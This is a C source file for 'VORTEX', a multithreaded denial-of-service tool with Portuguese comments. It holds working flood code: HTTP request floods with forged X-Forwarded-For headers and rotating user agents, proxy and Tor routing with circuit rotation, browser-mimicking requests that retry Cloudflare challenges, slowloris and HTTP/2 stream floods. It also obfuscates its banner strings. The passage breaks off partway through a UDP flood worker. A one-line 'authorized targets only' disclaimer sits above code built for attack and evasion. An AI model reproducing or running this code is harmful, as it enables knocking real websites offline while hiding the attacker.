/* VORTEX (C) — painel estilo KARMA-DDoS.
 * Strings dos banners codificadas em XOR 0x5A (xs()) e binario stripado
 * no build. Uso so em alvo seu / com autorizacao.
 * Compile: gcc -O3 -s -pthread -o vortex vortex.c
 */
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <ctype.h>
#include <errno.h>
#include <netdb.h>
#include <net/if.h>
#include <netinet/in.h>
#include <netinet/tcp.h>
#include <net/ethernet.h>
#include <netpacket/packet.h>
#include <pthread.h>
#include <signal.h>
#include <stdatomic.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <strings.h>
#include <sys/ioctl.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <time.h>
#include <termios.h>
#include <unistd.h>
#include <openssl/ssl.h>
#include <openssl/err.h>

/* ---------- cores ---------- */
#define C_RESET   "\x1b[0m"
#define C_CYAN    "\x1b[36m"
#define C_LCYAN   "\x1b[96m"
#define C_GREEN   "\x1b[32m"
#define C_LGREEN  "\x1b[92m"
#define C_YELLOW  "\x1b[33m"
#define C_LYEL    "\x1b[93m"
#define C_MAG     "\x1b[35m"
#define C_LMAG    "\x1b[95m"
#define C_RED     "\x1b[31m"
#define C_LRED    "\x1b[91m"
#define C_WHITE   "\x1b[37m"
#define C_LWHITE  "\x1b[97m"
#define C_MAIN    "\x1b[38;2;177;58;255m"

/* ---------- decoder XOR 0x5A (hex -> texto) ---------- */
static __thread char _xb[8192];
static char *xs(const char *hex) {
    int i, j = 0;
    for (i = 0; hex[i] && hex[i + 1]; i += 2) {
        unsigned v = 0;
        sscanf(hex + i, "%2x", &v);
        _xb[j++] = (char)(v ^ 0x5A);
    }
    _xb[j] = '\0';
    return _xb;
}
/* largura em colunas (conta codepoints UTF-8, nao bytes) */
static int utf8_w(const char *s) {
    int w = 0;
    for (; *s; s++)
        if ((unsigned char)*s < 0x80 || ((unsigned char)*s & 0xC0) != 0x80) w++;
    return w;
}

/* ---------- globais ---------- */
static volatile sig_atomic_t g_run = 1;
static long g_end_ms = 0;                 /* deadline monotonico (ms) */
static _Atomic long g_sent = 0, g_ok = 0, g_err = 0;
static int g_threads = 20, g_burst = 16, g_port = 80, g_use_proxy = 0;
static double g_rps = 0;
static int g_anon = 0, g_nolog = 0;
static char g_host[256] = "", g_path[512] = "/", g_scheme[8] = "http";
static char g_url[1024] = "";
static int g_tls = 0;                 /* https:// -> handshake TLS apos connect */
static SSL_CTX *g_ctx = NULL;
static __thread SSL *g_conn_ssl = NULL; /* SSL da conexao atual da thread */
static __thread int g_tls_skip = 0;      /* slowloris: varias fds por thread, sem TLS */
static char **g_proxies = NULL;
static int g_nproxies = 0;

static long now_ms(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return ts.tv_sec * 1000L + ts.tv_nsec / 1000000L;
}
static int running(void) { return g_run && now_ms() < g_end_ms; }
static void inc(int ok, long n) {
    atomic_fetch_add(&g_sent, n);
    if (ok) atomic_fetch_add(&g_ok, n);
    else    atomic_fetch_add(&g_err, n);
}
static void pace(void) { /* limite aproximado de RPS por thread */
    if (g_rps > 0 && g_threads > 0)
        usleep((useconds_t)(1e6 / (g_rps / g_threads)));
}
static void rnd_sleep_ms(int lo, int hi) {
    if (hi <= lo) return;
    usleep((useconds_t)(lo + rand() % (hi - lo)) * 1000);
}
static char *xstrdup(const char *s) {
    char *p = malloc(strlen(s) + 1);
    if (p) strcpy(p, s);
    return p;
}
static void trim(char *s) {
    char *e;
    while (*s && isspace((unsigned char)*s)) memmove(s, s + 1, strlen(s));
    e = s + strlen(s);
    while (e > s && isspace((unsigned char)e[-1])) *--e = '\0';
}
static void lower(char *s) { for (; *s; s++) *s = tolower((unsigned char)*s); }

static const char *UAS[] = {
    /* Chrome */
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_7_2) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux aarch64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Linux; Android 15; Pixel 9 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 14; SM-S928B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Mobile Safari/537.36",
    /* Edge */
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36 Edg/144.0.0.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_7_2) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36 Edg/144.0.0.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36 Edg/142.0.0.0",
    /* Firefox */
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:145.0) Gecko/20100101 Firefox/145.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14.7; rv:145.0) Gecko/20100101 Firefox/145.0",
    "Mozilla/5.0 (X11; Linux x86_64; rv:144.0) Gecko/20100101 Firefox/144.0",
    "Mozilla/5.0 (Android 15; Mobile; rv:145.0) Gecko/145.0 Firefox/145.0",
    "Mozilla/5.0 (X11; Linux x86_64; rv:131.0) Gecko/20100101 Firefox/131.0",
    /* Safari */
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 15_2) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/26.0 Safari/605.1.15",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_7_2) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.6 Safari/605.1.15",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 26_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/26.0 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPad; CPU OS 26_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/26.0 Mobile/15E148 Safari/604.1",
    /* Opera / Samsung / outros */
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36 OPR/121.0.0.0",
    "Mozilla/5.0 (Linux; Android 15; SM-S928B) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/144.0.0.0 Mobile Safari/537.36 SamsungBrowser/29.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36 Vivaldi/7.4.0.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36 YaBrowser/26.12.0.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36 Brave/1.0",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64; rv:127.0) Gecko/20100101 Firefox/127.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1",
};
static const char *PATHS[] = {
    "/", "/", "/", "/index.html", "/robots.txt", "/favicon.ico", "/?s=test",
    "/search?q=ddos", "/api", "/api/status", "/login", "/assets/app.js",
    "/assets/style.css", "/sitemap.xml", "/wp-login.php", "/", "/",
};
static const char *WP_PATHS[] = {
    "/wp-admin/", "/wp-login.php", "/xmlrpc.php", "/wp-json/", "/wp-json/wp/v2/posts",
    "/?rest_route=/%2F", "/wp-cron.php", "/feed/", "/?s=test", "/wp-login.php",
    "/xmlrpc.php", "/wp-json/", "/wp-content/", "/",
};
static const char *P2P_PATHS[] = {
    "/announce", "/announce.php", "/peer", "/dht", "/tracker", "/index.php?peer=1",
    "/api/peers", "/swarm", "/", "/announce?info_hash=test",
};

/* ---------- parse de alvo ---------- */
static void parse_target(const char *in) {
    char buf[1024];
    strncpy(buf, in, sizeof(buf) - 1); buf[sizeof(buf) - 1] = '\0';
    char *p = strchr(buf, ':');
    if (p && strstr(buf, "://")) {
        /* tem scheme */
        char *sep = strstr(buf, "://");
        size_t n = sep - buf;
        if (n >= sizeof(g_scheme)) n = sizeof(g_scheme) - 1;
        memcpy(g_scheme, buf, n); g_scheme[n] = '\0';
        memmove(buf, sep + 3, strlen(sep + 3) + 1);
    } else {
        strcpy(g_scheme, "http");
    }
    char *slash = strchr(buf, '/');
    char *portp = NULL;
    if (slash) { *slash = '\0'; portp = strchr(buf, ':'); }
    else portp = strchr(buf, ':');
    if (portp) {
        *portp = '\0';
        g_port = atoi(portp + 1);
        if (g_port <= 0) g_port = (strcmp(g_scheme, "https") == 0) ? 443 : 80;
    } else {
        g_port = (strcmp(g_scheme, "https") == 0) ? 443 : 80;
    }
    strncpy(g_host, buf, sizeof(g_host) - 1); g_host[sizeof(g_host) - 1] = '\0';
    g_path[0] = '\0';
    if (slash && slash[1]) strncpy(g_path, slash, sizeof(g_path) - 1);
    else strcpy(g_path, "/");
    g_tls = !strcmp(g_scheme, "https");
    snprintf(g_url, sizeof(g_url), "%s://%s:%d%s", g_scheme, g_host, g_port, g_path);
    /* path de ataque padrao vira / (paths aleatorios sao sorteados por metodo) */
    strcpy(g_path, "/");
}

static struct sockaddr_in g_ipcache; /* resolve uma vez, reusa nas threads */
static char g_ipcache_host[256] = "";

static int resolve_host(const char *host, struct sockaddr_in *out) {
    if (g_ipcache_host[0] && !strcmp(g_ipcache_host, host)) { *out = g_ipcache; return 0; }
    struct addrinfo hints = {0}, *res = NULL;
    hints.ai_family = AF_INET;
    hints.ai_socktype = SOCK_STREAM;
    if (getaddrinfo(host, NULL, &hints, &res) != 0 || !res) return -1;
    *out = *(struct sockaddr_in *)res->ai_addr;
    g_ipcache = *out;
    strncpy(g_ipcache_host, host, sizeof(g_ipcache_host) - 1);
    freeaddrinfo(res);
    return 0;
}

/* IP do alvo (hostname ou literal) via cache de DNS; -1 se falhar */
static int host_ip4(const char *host, unsigned char out[4]) {
    struct sockaddr_in a;
    if (resolve_host(host, &a) != 0) return -1;
    memcpy(out, &a.sin_addr.s_addr, 4);
    return 0;
}

static void load_proxies(void) {
    FILE *f = fopen("proxy.txt", "r");
    if (!f) { printf(" [*] sem proxy.txt — crie um na pasta do script (ip:porta, um por linha)\n"); return; }
    char line[256];
    while (fgets(line, sizeof(line), f)) {
        trim(line);
        if (!*line || line[0] == '#') continue;
        g_proxies = realloc(g_proxies, sizeof(char *) * (g_nproxies + 1));
        g_proxies[g_nproxies++] = xstrdup(line);
    }
    fclose(f);
    printf(" [*] %d proxies carregados\n", g_nproxies);
}
static const char *pick_proxy(void) {
    return g_nproxies ? g_proxies[rand() % g_nproxies] : NULL;
}

static int connect_proxy(const char *proxy, const char *host, int port) {
    char ip[64]; int pp;
    if (sscanf(proxy, "%63[^:]:%d", ip, &pp) != 2) return -1;
    struct sockaddr_in a;
    if (resolve_host(ip, &a) != 0) return -1;
    a.sin_port = htons((uint16_t)pp);
    int fd = socket(AF_INET, SOCK_STREAM, 0);
    if (fd < 0) return -1;
    struct timeval tv = {5, 0};
    setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));
    setsockopt(fd, SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof(tv));
    if (connect(fd, (struct sockaddr *)&a, sizeof(a)) != 0) { close(fd); return -1; }
    if (strcmp(g_scheme, "https") == 0) {
        char req[1024];
        snprintf(req, sizeof(req), "CONNECT %s:%d HTTP/1.1\r\nHost: %s:%d\r\n\r\n", host, port, host, port);
        if (send(fd, req, strlen(req), 0) < 0) { close(fd); return -1; }
        char buf[512]; if (recv(fd, buf, sizeof(buf) - 1, 0) <= 0) { close(fd); return -1; }
    }
    return fd;
}

static int connect_target(const char *host, int port, int use_proxy) {
    if (use_proxy) {
        const char *px = pick_proxy();
        if (px) {
            int fd = connect_proxy(px, host, port);
            if (fd >= 0) return fd;
        }
    }
    struct sockaddr_in a;
    if (resolve_host(host, &a) != 0) return -1;
    a.sin_port = htons((uint16_t)port);
    int fd = socket(AF_INET, SOCK_STREAM, 0);
    if (fd < 0) return -1;
    struct timeval tv = {2, 0};
    setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));
    setsockopt(fd, SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof(tv));
    if (connect(fd, (struct sockaddr *)&a, sizeof(a)) != 0) { close(fd); return -1; }
    if (g_tls && g_ctx && !g_tls_skip) { /* handshake TLS: https:// de verdade, nao HTTP puro na 443 */
        SSL *ssl = SSL_new(g_ctx);
        if (!ssl || SSL_set_fd(ssl, fd) != 1 || SSL_connect(ssl) != 1) {
            if (ssl) SSL_free(ssl);
            close(fd); return -1;
        }
        g_conn_ssl = ssl;
    }
    return fd;
}

static ssize_t c_send(int fd, const void *b, size_t n, int flags) {
    (void)flags;
    return g_conn_ssl ? SSL_write(g_conn_ssl, b, (int)n) : send(fd, b, n, 0);
}
static ssize_t c_recv(int fd, void *b, size_t n, int flags) {
    (void)flags;
    return g_conn_ssl ? SSL_read(g_conn_ssl, b, (int)n) : recv(fd, b, n, 0);
}
static void c_close(int fd) {
    if (g_conn_ssl) { SSL_shutdown(g_conn_ssl); SSL_free(g_conn_ssl); g_conn_ssl = NULL; }
    close(fd);
}

static char *build_req(const char *method, int mode) {
    const char *path = g_path;
    if (mode & 8) {
        if (mode & 32) path = P2P_PATHS[rand() % (sizeof(P2P_PATHS) / sizeof(*P2P_PATHS))];
        else if (mode & 16) path = WP_PATHS[rand() % (sizeof(WP_PATHS) / sizeof(*WP_PATHS))];
        else path = PATHS[rand() % (sizeof(PATHS) / sizeof(*PATHS))];
    }
    char buf[4096];
    char xff[128] = "";
    if (mode & 2)
        snprintf(xff, sizeof(xff), "X-Forwarded-For: %d.%d.%d.%d\r\nX-Real-IP: %d.%d.%d.%d\r\n",
                 1 + rand() % 223, rand() % 255, rand() % 255, 1 + rand() % 254,
                 1 + rand() % 223, rand() % 255, rand() % 255, 1 + rand() % 254);
    char body[64] = "";
    if (strcmp(method, "POST") == 0) strcpy(body, "a=b&test=1");
    snprintf(buf, sizeof(buf),
        "%s %s HTTP/1.1\r\n"
        "Host: %s\r\n"
        "User-Agent: %s\r\n"
        "Accept: */*\r\n"
        "Connection: %s\r\n"
        "%s"
        "\r\n",
        method, path, g_host, UAS[rand() % (sizeof(UAS) / sizeof(*UAS))],
        (mode & 4) ? "keep-alive" : "close", xff);
    char *r = xstrdup(buf);
    if (strcmp(method, "POST") == 0) {
        char *extra = malloc(strlen(r) + 128);
        sprintf(extra, "%sContent-Type: application/x-www-form-urlencoded\r\nContent-Length: %zu\r\n\r\n%s", r, strlen(body), body);
        free(r); r = extra;
    }
    return r;
}

/* ---------- L7 workers ---------- */
#define M_PROXY 1
#define M_SPOOF 2
#define M_KEEP  4
#define M_RAND  8
#define M_WP    16
#define M_P2P   32

/* mode>>8: 1=GET 2=POST 3=HEAD ; mode & 0xFF: M_* */
static void *w_http(void *arg) {
    int mode = (int)(long)arg;
    int m = (mode >> 8) & 0xFF;
    const char *method = m == 2 ? "POST" : (m == 3 ? "HEAD" : "GET");
    while (running()) {
        pace();
        int fd = connect_target(g_host, g_port, mode & M_PROXY);
        if (fd < 0) { inc(0, 1); continue; }
        char *req = build_req(method, mode & 0xFF);
        int ok = c_send(fd, req, strlen(req), 0) == (ssize_t)strlen(req);
        free(req);
        if (mode & M_KEEP) {
            char tmp[256];
            while (running()) {
                req = build_req(method, mode & 0xFF);
                if (c_send(fd, req, strlen(req), 0) < 0) { free(req); break; }
                free(req);
                if (c_recv(fd, tmp, sizeof(tmp), 0) <= 0) break;
                inc(1, 1);
            }
            inc(ok, 1);
        } else {
            char tmp[64];
            if (c_recv(fd, tmp, sizeof(tmp), 0) > 0) ok = 1;
            inc(ok, 1);
        }
        c_close(fd);
        rnd_sleep_ms(0, 2);
    }
    return NULL;
}


/* ---------- Cloudflare: navegador + cookies + redirect ---------- */
__thread char cf_jar[2048]; /* "n1=v1; n2=v2" — um jar por thread */

static void cf_store_cookie(const char *line) {
    while (*line == ' ' || *line == '\t') line++;
    const char *eq = strchr(line, '=');
    if (!eq || eq == line) return;
    char name[128]; size_t nlen = (size_t)(eq - line);
    if (nlen >= sizeof(name)) return;
    memcpy(name, line, nlen); name[nlen] = 0;
    const char *semi = strchr(eq, ';');
    char pair[256];
    size_t vlen = semi ? (size_t)(semi - line) : strlen(line);
    if (vlen >= sizeof(pair)) vlen = sizeof(pair) - 1;
    memcpy(pair, line, vlen); pair[vlen] = 0;
    char jar[2048]; strcpy(jar, cf_jar);
    char *save = NULL, *tok = strtok_r(jar, "; ", &save);
    char out[2048] = "";
    while (tok) {
        if (strncmp(tok, name, strlen(name)) != 0 || tok[strlen(name)] != '=') {
            if (out[0]) strcat(out, "; ");
            strcat(out, tok);
        }
        tok = strtok_r(NULL, "; ", &save);
    }
    if (out[0]) strcat(out, "; ");
    strcat(out, pair);
    strncpy(cf_jar, out, sizeof(cf_jar) - 1);
    cf_jar[sizeof(cf_jar) - 1] = 0;
}

/* le o cabecalho da resposta; devolve status e guarda cookies/Location */
static int cf_read_head(int fd, char *buf, size_t cap, int *status, char *loc, size_t locsz) {
    size_t n = 0; *status = 0; loc[0] = 0;
    while (n + 1 < cap) {
        ssize_t r = recv(fd, buf + n, cap - 1 - n, 0);
        if (r <= 0) break;
        n += (size_t)r; buf[n] = 0;
        if (strstr(buf, "\r\n\r\n")) break;
        if (n >= 8192) break;
    }
    if (!n) return 0;
    if (sscanf(buf, "HTTP/%*s %d", status) != 1) return 0;
    char *save = NULL;
    strtok_r(buf, "\r\n", &save); /* linha de status */
    char *line;
    while ((line = strtok_r(NULL, "\r\n", &save))) {
        if (!strncasecmp(line, "Set-Cookie:", 11)) cf_store_cookie(line + 11);
        else if (!strncasecmp(line, "Location:", 9)) {
            const char *v = line + 9;
            while (*v == ' ' || *v == '\t') v++;
            strncpy(loc, v, locsz - 1); loc[locsz - 1] = 0;
        }
    }
    return 1;
}

static char *cf_build(const char *path, int keep) {
    char cookie[2200] = "";
    if (cf_jar[0]) snprintf(cookie, sizeof(cookie), "Cookie: %s\r\n", cf_jar);
    char buf[4096];
    snprintf(buf, sizeof(buf),
        "GET %s HTTP/1.1\r\n"
        "Host: %s\r\n"
        "User-Agent: %s\r\n"
        "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9\r\n"
        "Accept-Language: en-US,en;q=0.9,pt-BR;q=0.8,pt;q=0.7\r\n"
        "Accept-Encoding: gzip, deflate, br\r\n"
        "Sec-CH-UA: \"Google Chrome\";v=\"136\", \"Chromium\";v=\"136\", \"Not.A/Brand\";v=\"99\"\r\n"
        "Sec-CH-UA-Mobile: ?0\r\n"
        "Sec-CH-UA-Platform: \"Linux\"\r\n"
        "Sec-Fetch-Dest: document\r\n"
        "Sec-Fetch-Mode: navigate\r\n"
        "Sec-Fetch-Site: none\r\n"
        "Sec-Fetch-User: ?1\r\n"
        "Upgrade-Insecure-Requests: 1\r\n"
        "Priority: u=0, i\r\n"
        "Connection: %s\r\n"
        "%s"
        "\r\n",
        path, g_host, UAS[rand() % (sizeof(UAS) / sizeof(*UAS))],
        keep ? "keep-alive" : "close", cookie);
    return xstrdup(buf);
}

#define CF_KEEP  1
#define CF_FRESH 2
#define CF_PROXY 4

static void *w_cf(void *arg) {
    int m = (int)(long)arg;
    int use_proxy = m & CF_PROXY;
    if (m & CF_FRESH) {
        /* handshake completo por rodada: redirect + retry no desafio 403/503 */
        while (running()) {
            pace();
            char path[512]; strcpy(path, "/");
            int ok = 0, st = 0;
            for (int hop = 0; hop < 6 && running(); hop++) {
                int fd = connect_target(g_host, g_port, use_proxy);
                if (fd < 0) break;
                char *req = cf_build(path, 0);
                int sent = c_send(fd, req, strlen(req), 0) > 0;
                free(req);
                char head[16384]; char loc[512];
                int got = sent && cf_read_head(fd, head, sizeof(head), &st, loc, sizeof(loc));
                c_close(fd);
                if (!got) break;
                if ((st == 301 || st == 302 || st == 303 || st == 307 || st == 308) && loc[0] == '/') {
                    strncpy(path, loc, sizeof(path) - 1); path[sizeof(path) - 1] = '\0'; continue;
                }
                if ((st == 403 || st == 503) && hop < 5) {
                    usleep(200000 + rand() % 400000); /* espera o cf_clearance assentar */
                    continue;
                }
                ok = (st >= 200 && st < 400);
                break;
            }
            inc(ok, 1);
            rnd_sleep_ms(0, 3);
        }
    } else {
        /* keep-alive: uma conexao, headers de navegador + cookies a cada request */
        int fd = -1;
        while (running()) {
            pace();
            if (fd < 0) fd = connect_target(g_host, g_port, use_proxy);
            if (fd < 0) { inc(0, 1); rnd_sleep_ms(50, 150); continue; }
            char *req = cf_build("/", 1);
            int sent = c_send(fd, req, strlen(req), 0) > 0;
            free(req);
            if (!sent) { c_close(fd); fd = -1; continue; }
            char head[16384]; char loc[512]; int st = 0;
            if (!cf_read_head(fd, head, sizeof(head), &st, loc, sizeof(loc))) { c_close(fd); fd = -1; continue; }
            inc(st >= 200 && st < 400, 1);
            if (st == 403 || st == 503) { c_close(fd); fd = -1; } /* reabre p/ renovar cookies */
        }
        if (fd >= 0) c_close(fd);
    }
    return NULL;
}

static void *w_slowloris(void *unused) {
    (void)unused;
    g_tls_skip = 1;
    int fds[8];
    for (int i = 0; i < 8; i++) fds[i] = -1;
    while (running()) {
        int open = 0;
        for (int i = 0; i < 8; i++) if (fds[i] >= 0) open++;
        if (open < 8) {
            int fd = connect_target(g_host, g_port, g_use_proxy);
            if (fd >= 0) {
                char req[512];
                snprintf(req, sizeof(req), "GET / HTTP/1.1\r\nHost: %s\r\nUser-Agent: %s\r\n",
                         g_host, UAS[rand() % (sizeof(UAS) / sizeof(*UAS))]);
                send(fd, req, strlen(req), 0);
                inc(1, 1);
                for (int k = 0; k < 8; k++) if (fds[k] < 0) { fds[k] = fd; break; }
            } else inc(0, 1);
        }
        for (int i = 0; i < 8; i++) {
            if (fds[i] >= 0) {
                const char *t = "X-a: b\r\n";
                if (send(fds[i], t, strlen(t), 0) < 0) { close(fds[i]); fds[i] = -1; }
                else inc(1, 1);
            }
        }
        for (int s = 0; s < 5 && running(); s++) usleep(1000000 / 10);
    }
    for (int i = 0; i < 8; i++) if (fds[i] >= 0) close(fds[i]);
    return NULL;
}

static void *w_pps(void *unused) {
    (void)unused;
    while (running()) {
        pace();
        int fd = connect_target(g_host, g_port, 0);
        if (fd < 0) { inc(0, 1); continue; }
        char *req = build_req("GET", M_RAND);
        inc(c_send(fd, req, strlen(req), 0) > 0, 1);
        free(req);
        c_close(fd);
    }
    return NULL;
}

static void *w_flood(void *unused) {
    (void)unused;
    static const char *mets[] = {"GET", "POST", "HEAD"};
    while (running()) {
        pace();
        int fd = connect_target(g_host, g_port, 0);
        if (fd < 0) { inc(0, 1); continue; }
        const char *m = mets[rand() % 3];
        char *req = build_req(m, M_RAND);
        int ok = c_send(fd, req, strlen(req), 0) > 0;
        free(req);
        char tmp[64];
        if (ok && c_recv(fd, tmp, sizeof(tmp), 0) > 0) inc(1, 1);
        else inc(ok, 1);
        c_close(fd);
    }
    return NULL;
}

static void *w_mix(void *unused) {
    (void)unused;
    static const int modes[] = {1, 2, 3, 1 | M_KEEP, 1 | M_RAND};
    while (running()) {
        int m = modes[rand() % (sizeof(modes) / sizeof(*modes))];
        w_http((void *)(long)m);
        /* w_http ja roda ate acabar; aqui so entra uma vez por thread */
        break;
    }
    return NULL;
}

static void *w_tor(void *unused) {
    (void)unused;
    while (running()) {
        pace();
        int fd = socket(AF_INET, SOCK_STREAM, 0);
        if (fd < 0) continue;
        struct sockaddr_in a = {0};
        a.sin_family = AF_INET; a.sin_port = htons(9050);
        inet_pton(AF_INET, "127.0.0.1", &a.sin_addr);
        struct timeval tv = {5, 0};
        setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));
        if (connect(fd, (struct sockaddr *)&a, sizeof(a)) != 0) { close(fd); inc(0, 1); continue; }
        unsigned char greet[] = {0x05, 0x01, 0x00};
        unsigned char resp[2];
        send(fd, greet, sizeof(greet), 0);
        if (recv(fd, resp, sizeof(resp), 0) != 2 || resp[1] != 0) { close(fd); inc(0, 1); continue; }
        unsigned char req[512];
        int n = 4;
        req[0] = 0x05; req[1] = 0x01; req[2] = 0x00; req[3] = 0x03;
        unsigned char ip[4];
        if (host_ip4(g_host, ip) != 0) { close(fd); inc(0, 1); continue; }
        req[n++] = 4;
        memcpy(req + n, ip, 4); n += 4;
        req[n++] = (unsigned char)(g_port >> 8);
        req[n++] = (unsigned char)(g_port & 0xFF);
        if (send(fd, req, n, 0) < 0) { close(fd); inc(0, 1); continue; }
        unsigned char r2[10];
        if (recv(fd, r2, sizeof(r2), 0) < 10 || r2[1] != 0) { close(fd); inc(0, 1); continue; }
        char *q = build_req("GET", M_RAND);
        int ok = send(fd, q, strlen(q), 0) == (ssize_t)strlen(q);
        free(q);
        inc(ok, 1);
        close(fd);
        static __thread int tor_ok;
        if (ok && ++tor_ok >= 40) {
            tor_ok = 0;
            int cfd = socket(AF_INET, SOCK_STREAM, 0);
            if (cfd >= 0) {
                struct sockaddr_in ca = {0};
                ca.sin_family = AF_INET; ca.sin_port = htons(9051);
                inet_pton(AF_INET, "127.0.0.1", &ca.sin_addr);
                struct timeval tv = {1, 0};
                setsockopt(cfd, SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof(tv));
                if (connect(cfd, (struct sockaddr *)&ca, sizeof(ca)) == 0)
                    send(cfd, "SIGNAL NEWNYM\r\n", 15, 0);
                close(cfd);
            }
        }
        rnd_sleep_ms(0, 3);
    }
    return NULL;
}

static void h2_send_headers(int fd, uint32_t sid, const char *path, const char *host) {
    unsigned char f[1024]; size_t n = 0;
    f[n++] = 0x82; /* :method GET */
    f[n++] = 0x86; /* :scheme http */
    f[n++] = 0x44; /* literal inc-index, nome 4 = :path */
    f[n++] = (unsigned char)strlen(path);
    memcpy(f + n, path, strlen(path)); n += strlen(path);
    f[n++] = 0x41; /* literal inc-index, nome 1 = :authority */
    f[n++] = (unsigned char)strlen(host);
    memcpy(f + n, host, strlen(host)); n += strlen(host);
    unsigned char hdr[9];
    hdr[0] = (n >> 16) & 0xFF; hdr[1] = (n >> 8) & 0xFF; hdr[2] = n & 0xFF;
    hdr[3] = 0x01; hdr[4] = 0x05; /* HEADERS, END_STREAM|END_HEADERS */
    hdr[5] = (sid >> 24) & 0xFF; hdr[6] = (sid >> 16) & 0xFF;
    hdr[7] = (sid >> 8) & 0xFF; hdr[8] = sid & 0xFF;
    c_send(fd, hdr, sizeof(hdr), 0);
    c_send(fd, f, n, 0);
}

static void *w_h2(void *arg) {
    int use_proxy = (int)(long)arg;
    while (running()) {
        pace();
        int fd = connect_target(g_host, g_port, use_proxy);
        if (fd < 0) { inc(0, 1); continue; }
        static const char preface[] = "PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n";
        unsigned char settings[9] = {0, 0, 0, 0x04, 0, 0, 0, 0, 0};
        c_send(fd, preface, sizeof(preface) - 1, 0);
        c_send(fd, settings, sizeof(settings), 0);
        uint32_t sid = 1;
        while (running()) {
            pace();
            const char *path = (rand() % 2)
                ? PATHS[rand() % (sizeof(PATHS) / sizeof(*PATHS))] : "/";
            h2_send_headers(fd, sid, path, g_host);
            char tmp[256];
            if (c_recv(fd, tmp, sizeof(tmp), 0) > 0) inc(1, 1);
            else { inc(0, 1); break; }
            sid += 2;
            if (sid > 0x7FFFFFFF) break;
        }
        c_close(fd);
    }
    return NULL;
}

/* ---------- L4 workers ---------- */
static void *w_udp(void *arg) {
    (void)arg;
    int fd = socket(AF_INET, SOCK_DGRAM, 0);
    if (fd < 0) return NULL;
    setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &(int){1}, sizeof(int));
    int bufsz = 4 * 1024 * 1024;
    setsockopt(fd, SOL_SOCKET, SO_SNDBUF, &bufsz, sizeof(bufsz));
#if defined(SO_REUSEPORT)
    setsockopt(fd, SOL_SOCKET, SO_REUSEPORT, &(int){1}, sizeof(int));
#endif
    struct sockaddr_in dst = {0};
    dst.sin_family = AF_INET; dst.sin_port = htons((uint16_t)g_port);
